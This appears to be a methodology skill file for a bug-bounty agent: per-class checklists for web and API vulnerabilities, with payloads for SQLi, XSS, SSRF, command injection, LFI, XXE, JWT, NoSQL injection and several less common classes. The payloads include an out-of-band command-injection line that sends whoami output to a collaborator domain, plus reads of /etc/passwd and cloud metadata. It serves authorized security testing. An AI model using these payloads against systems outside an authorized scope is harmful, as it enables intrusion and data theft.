---
name: vuln-test-checklists
description: "Terse per-class operational test checklists (tick-off form) for web/API bug bounty — input points, the probes that matter, and the bypass variants per vuln class, so the hunt/validate loop can self-audit 'did I test every vector?'. Includes payloads for orphan classes with no dedicated skill (CSPT, mass-assignment, DOM clobbering, ORM leak). Use via rag_search when planning or auditing coverage on a surface."
capability_id: vuln-test-checklists
doc_id: vuln-test-checklists
category: methodology
vuln_class: recon
impact_tier: 3
sources:
  - PayloadsAllTheThings (MIT)
tags: [rce, command-injection, deserialization, ssrf, sqli, xss, idor, xxe, ssti, lfi, path-traversal, auth-bypass, csrf, open-redirect, race-condition, account-takeover, info-disclosure]
---

# Vuln Test Checklists

Terse per-class coverage checklists — tick off the vectors you actually probed so a surface is audited, not guessed.

## When to use

Pull via `rag_search` while planning a hunt or auditing coverage on a surface — answer "did I test every input point and bypass variant for this class?" before declaring a host clean. Not a payload encyclopedia; a self-audit grid. The four orphan classes (CSPT, mass-assignment, DOM clobbering, ORM leak) carry payloads here because no dedicated skill covers them.

## SQL injection
- [ ] Enumerate input points: GET/POST/cookie/headers (User-Agent, Referer, X-Forwarded-For)/JSON fields
- [ ] Per param: `'` → 500/error/changed response; paired probe `'`breaks vs `''`fixes = strong signal
- [ ] Boolean: `1' AND '1'='1` vs `1' AND '1'='2`; Time: `'||pg_sleep(5)--`, `' AND SLEEP(5)-- -`, `'; WAITFOR DELAY '0:0:5'--`
- [ ] UNION: `' ORDER BY N-- -` for column count, then `' UNION SELECT 1,2,3-- -`; pull `@@version`/`version()`
- [ ] No output → boolean/time blind char-by-char; errors visible → error-based
- [ ] WAF bypass: JSON operators, inline `/**/` comments, case `SeLeCt`, unicode/double-encode; sqlmap tampers (randomcase, space2comment)

## XSS
- [ ] Map every reflection: URL params, path, headers, body, stored fields (name, bio, filename, comment)
- [ ] Context-test each sink: HTML body, attribute, JS string, URL, CSS — payload must break THAT context
- [ ] Reflected probes: `"><svg onload=alert(1)>`, `'-alert(1)-'`, `javascript:alert(1)`
- [ ] DOM: grep JS for `innerHTML`, `document.write`, `eval`, `location`, `postMessage` sinks fed by `location.*`
- [ ] Stored: submit, then view in every render path (admin panel, export, email, API JSON)
- [ ] Filter bypass: case, no-paren (`onerror=alert\`1\``), encoded entities, mutation XSS, polyglot

## SSRF
- [ ] Find URL-consuming params: `url=`, `redirect=`, `image=`, `webhook=`, `callback=`, `proxy=`, XML/SVG/PDF render
- [ ] Probe with collaborator/burp domain; confirm DNS+HTTP hit from server IP
- [ ] Internal targets: `127.0.0.1`, `localhost`, `169.254.169.254` (cloud metadata), `[::1]`, `0.0.0.0`
- [ ] Bypass filters: decimal IP, octal, `127.0.0.1.nip.io`, `@`-tricks, redirect-to-internal, DNS rebinding
- [ ] Scheme abuse: `file://`, `gopher://`, `dict://`, `ftp://` for non-HTTP impact
- [ ] Blind → time-based / OOB; confirm impact (metadata creds, internal admin, port scan)

## SSTI
- [ ] Test reflected input with `${7*7}`, `{{7*7}}`, `#{7*7}`, `<%= 7*7 %>` — look for `49`
- [ ] Identify engine from which syntax evaluates (Jinja2/Twig/Freemarker/Velocity/ERB)
- [ ] Escalate to RCE: Jinja2 `{{config.__class__...}}`, Freemarker `freemarker.template.utility.Execute`
- [ ] Distinguish from XSS — SSTI evaluates server-side (math runs without a browser)

## IDOR
- [ ] Enumerate object refs: numeric IDs, UUIDs, hashes, filenames, account/order/doc params
- [ ] Two accounts: capture A's request, replay with B's session → A's data returned = IDOR
- [ ] Method/param tricks: change GET→POST, add `?id[]=`, wrap in array, swap path segment
- [ ] Check every CRUD verb (read AND write/delete on others' objects)
- [ ] Predictable refs (sequential IDs) widen impact to mass-extraction

## CSRF
- [ ] State-changing request with no/weak anti-CSRF token (or token not validated)
- [ ] Remove token → still works? Reuse another user's token? Swap to GET?
- [ ] SameSite cookie check: `None`/absent = exploitable cross-site
- [ ] Build PoC form auto-submit; confirm action executes as victim
- [ ] JSON endpoints: try `text/plain` content-type, missing CORS preflight

## Command injection
- [ ] Find OS-command sinks: ping/dns tools, file converters, archive, `exec`-style params
- [ ] Separators: `; id`, `| id`, `&& id`, `` `id` ``, `$(id)`, `%0a id`
- [ ] Blind → time (`; sleep 5`) or OOB DNS (`; nslookup $(whoami).collab`)
- [ ] Bypass filters: `${IFS}`, quotes `i""d`, `$@`, hex/base64-decode chains

## LFI / path traversal
- [ ] File params: `file=`, `page=`, `template=`, `path=`, `download=`, `lang=`
- [ ] `../../../../etc/passwd`, encoded `..%2f`, `..%252f`, null `%00`, `....//`
- [ ] PHP wrappers: `php://filter/convert.base64-encode/resource=`, `data://`, `expect://`
- [ ] LFI→RCE: log poisoning, `/proc/self/environ`, session files, upload+include
- [ ] Read source/config (`config.php`, `.env`, cloud creds)

## XXE
- [ ] XML accepted anywhere: SOAP, SVG, DOCX/XLSX, RSS, SAML, file upload
- [ ] In-band: `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]>` + reference in body
- [ ] Blind/OOB: external DTD → exfil via parameter entities to collaborator
- [ ] SSRF via XXE: `SYSTEM "http://169.254.169.254/..."`
- [ ] Billion-laughs only in authorized DoS scope — otherwise skip

## Deserialization
- [ ] Spot serialized blobs: Java (`rO0`/`AC ED`), PHP (`O:`), .NET (`AAEAAAD`), Python pickle, Ruby
- [ ] Identify lib + gadget chain (ysoserial Java/.NET; phpggc PHP)
- [ ] Test for insecure deserialization via property-oriented gadget → RCE
- [ ] OOB confirm before claiming impact

## JWT
- [ ] `alg:none` accepted? Strip signature, set `"alg":"none"`
- [ ] Algorithm confusion RS256→HS256 (sign with public key as HMAC secret)
- [ ] Weak HMAC secret → crack with hashcat/jwt_tool wordlist
- [ ] `kid` injection (path traversal / SQLi), `jku`/`x5u` header SSRF
- [ ] Claim tampering: bump `exp`, swap `sub`/`role`/`user_id`

## OAuth / SAML / SSO
- [ ] `redirect_uri` validation: open redirect, path append, subdomain, `//evil`, `.evil.com`
- [ ] `state` param present + validated (CSRF on the callback)?
- [ ] Authorization code leak via Referer / open redirect chain; code reuse
- [ ] SAML: signature stripping, XML signature wrapping, comment-injection in NameID, `xmlns` tricks
- [ ] IdP-mixup / token-substitution; pre-account-takeover via unverified email link

## Account takeover
- [ ] Password reset: token predictability, no expiry/reuse, host-header poisoning of reset link
- [ ] Email change: no re-auth, no confirmation, race the verification
- [ ] Response/status manipulation on login (2FA step, `success:true` tamper)
- [ ] OAuth email-collision / unverified-email linking
- [ ] Session fixation, leaked session in URL/logs

## Business logic
- [ ] Map the intended flow, then break ordering: skip steps, replay final step directly
- [ ] Negative/overflow quantities, price/discount tampering, currency confusion
- [ ] Coupon/referral reuse, free-trial reset, role/tier upgrade via param
- [ ] Workflow state bypass (approve own request, ship without pay)

## Race condition
- [ ] Find limited-use actions: coupons, withdrawals, votes, invites, redeem
- [ ] Fire N parallel identical requests (single-packet attack / Turbo Intruder)
- [ ] Confirm over-redemption / double-spend / limit-bypass
- [ ] TOCTOU on check-then-act state

## CORS
- [ ] Reflect arbitrary `Origin`? `Access-Control-Allow-Origin: <evil>` + `Allow-Credentials: true`
- [ ] `null` origin accepted? Subdomain/prefix/suffix match weakness?
- [ ] Confirm a credentialed cross-origin read of sensitive data
- [ ] (See attack-patterns-reference V1–V8 CORS variants)

## Open redirect
- [ ] Redirect params: `next=`, `url=`, `return=`, `dest=`, `continue=`
- [ ] `//evil.com`, `https:evil.com`, `/\evil.com`, `@evil.com`, whitelisted-domain bypass
- [ ] Chain into OAuth code theft / SSRF / phishing impact (alone = low sev)

## Request smuggling
- [ ] CL.TE / TE.CL / TE.TE desync probes (timing-based detection first)
- [ ] Confirm front/back-end disagreement on body length
- [ ] Impact: cache poisoning, request hijack, auth bypass, internal route access
- [ ] Use HTTP Request Smuggler; never DoS the queue

## GraphQL
- [ ] Introspection enabled? Dump schema (`__schema`)
- [ ] IDOR/authz per resolver — query other users' nodes
- [ ] Batching/aliasing for brute force & rate-limit bypass
- [ ] Injection in resolver args (SQLi/NoSQLi); deeply-nested query DoS (authorized only)
- [ ] Mutations exposing privileged operations

## NoSQL injection
- [ ] Operator injection: `{"$ne":null}`, `{"$gt":""}`, `{"$regex":"^a"}`
- [ ] Auth bypass: `username[$ne]=&password[$ne]=`
- [ ] JSON vs urlencoded body forms; `$where` JS injection (Mongo)
- [ ] Blind extraction char-by-char via `$regex`

## Prototype pollution
- [ ] Client-side: `?__proto__[x]=y`, `?constructor[prototype][x]=y` → gadget → DOM XSS
- [ ] Server-side: JSON body with `__proto__` key (see SSPP probe + orphan note below)
- [ ] Find gadget: a later read of an undefined property that flows to a sink
- [ ] Confirm pollution persists across the request handling

## API key leaks
- [ ] Grep JS bundles, source maps, mobile apps, git history for keys/tokens
- [ ] Classify + validate the key (is it live? what scope?)
- [ ] Test impact: read/write to the backing service in-scope only
- [ ] Hardcoded creds in error messages / debug endpoints

## Brute force / rate limit
- [ ] Login, OTP/2FA, reset-token, coupon endpoints — is there a cap?
- [ ] Bypass: rotate IP (X-Forwarded-For), casing, null byte, parallel, distributed
- [ ] OTP entropy + lockout; confirm a real cracking path, not theory

## Clickjacking
- [ ] Missing `X-Frame-Options` / `frame-ancestors` CSP on a sensitive action?
- [ ] Build framing PoC; demonstrate a state-changing click
- [ ] Low sev alone — pair with a real action to matter

## CRLF
- [ ] Inject `%0d%0a` into headers/redirect/log params
- [ ] Header injection → response splitting, cookie set, cache poisoning
- [ ] Confirm the injected header reaches the response

## CSPT
Client-side path traversal — a path segment you control is concatenated into a
URL the page then fetches (XHR/`fetch`/`<script src>`), letting you redirect the
request to an attacker-chosen same-origin endpoint (→ XSS, CSRF-token theft, info leak).
- [ ] Find client-side requests built from URL/path input (grep JS for `fetch(`, `axios`, `XMLHttpRequest`, template literals with `location`)
- [ ] Inject `../` / `..%2f` / `%2e%2e%2f` into the controllable path segment; watch the outbound request in DevTools Network
- [ ] Redirect the fetch to a JSON endpoint you control on the same origin; check the response is parsed/rendered
- [ ] Chain: CSPT → load attacker JSON into a sink → XSS; or CSPT → hit a state-changing endpoint → CSRF

Payloads:
- `../../api/me` · `..%2f..%2fapi%2fme` · `%2e%2e%2f%2e%2e%2fadmin`
- `....//....//` (filter-bypass doubling) · `..;/` (Tomcat) · `%252e%252e%252f` (double-encode)

> Source: PayloadsAllTheThings (MIT)

## Mass assignment
Over-posting extra fields a client shouldn't control (role, isAdmin, balance,
verified) because the binder auto-maps the whole request body to the model.
- [ ] Capture a legit create/update request; diff the response object for fields not in the form (`id`, `role`, `is_admin`, `verified`, `owner_id`, `price`)
- [ ] Re-send adding those fields in the JSON body; confirm the privileged field changed server-side
- [ ] Try nested/dotted variants the framework may bind: `user[role]`, `role`, `roles[]`, `account.balance`
- [ ] Wrap in arrays/objects to dodge naive filters: `{"role":"admin"}`, `{"user":{"role":"admin"}}`

Payloads:
- `"role":"admin"` · `"isAdmin":true` · `"verified":true` · `"account_balance":999999`
- `"user_id":<victim>` · `"id":<other>` (assignment → IDOR) · `"permissions":["*"]`

> Source: PayloadsAllTheThings (MIT)

## DOM clobbering
Inject named HTML elements (`id`/`name`) so `window.X`/`document.X` resolves to
your element instead of an expected variable — overrides config used by later JS (→ XSS, logic bypass).
- [ ] Find JS reading globals without declaration (`if (window.config)`, `x = x || {}`, `document.getElementById` fallbacks)
- [ ] If HTML injection (no script) is possible, clobber the referenced name
- [ ] Verify the clobbered value flows into a sink (`innerHTML`, `script.src`, redirect)

Payloads:
- `<a id=x href="javascript:alert(1)">` · `<a id=x name=x href=...>` (collection)
- `<form id=x><input name=attributes></form>` · `<img name=body>` (clobber `document.body`)
- two-level: `<a id=cfg><a id=cfg name=url href="//evil">` → `cfg.url`

> Source: PayloadsAllTheThings (MIT)

## ORM leak
ORM/GraphQL filter operators leak data the API never meant to expose — operator
injection in a `where`/filter param pulls other users' rows or hidden columns.
- [ ] Find list/filter endpoints taking structured query params (`?filter=`, GraphQL `where:`, `?sort=`, `?fields=`)
- [ ] Inject operator objects: `{"password":{"$ne":null}}`, `{"email":{"contains":"@"}}`, `{"id":{"gt":0}}`
- [ ] Request relations/columns not in the UI (`?include=user.password_hash`, GraphQL nested selection on a sibling type)
- [ ] Confirm cross-tenant rows or sensitive columns return

Payloads:
- `filter[role][$ne]=user` · `?where[id][gte]=0` · `?orderBy=password`
- GraphQL: `{ users(where:{}) { id email passwordHash } }` · `?select=*`

> Source: PayloadsAllTheThings (MIT)

> Arsenal (GPL-3.0) consulted as a coverage map only; no content copied.
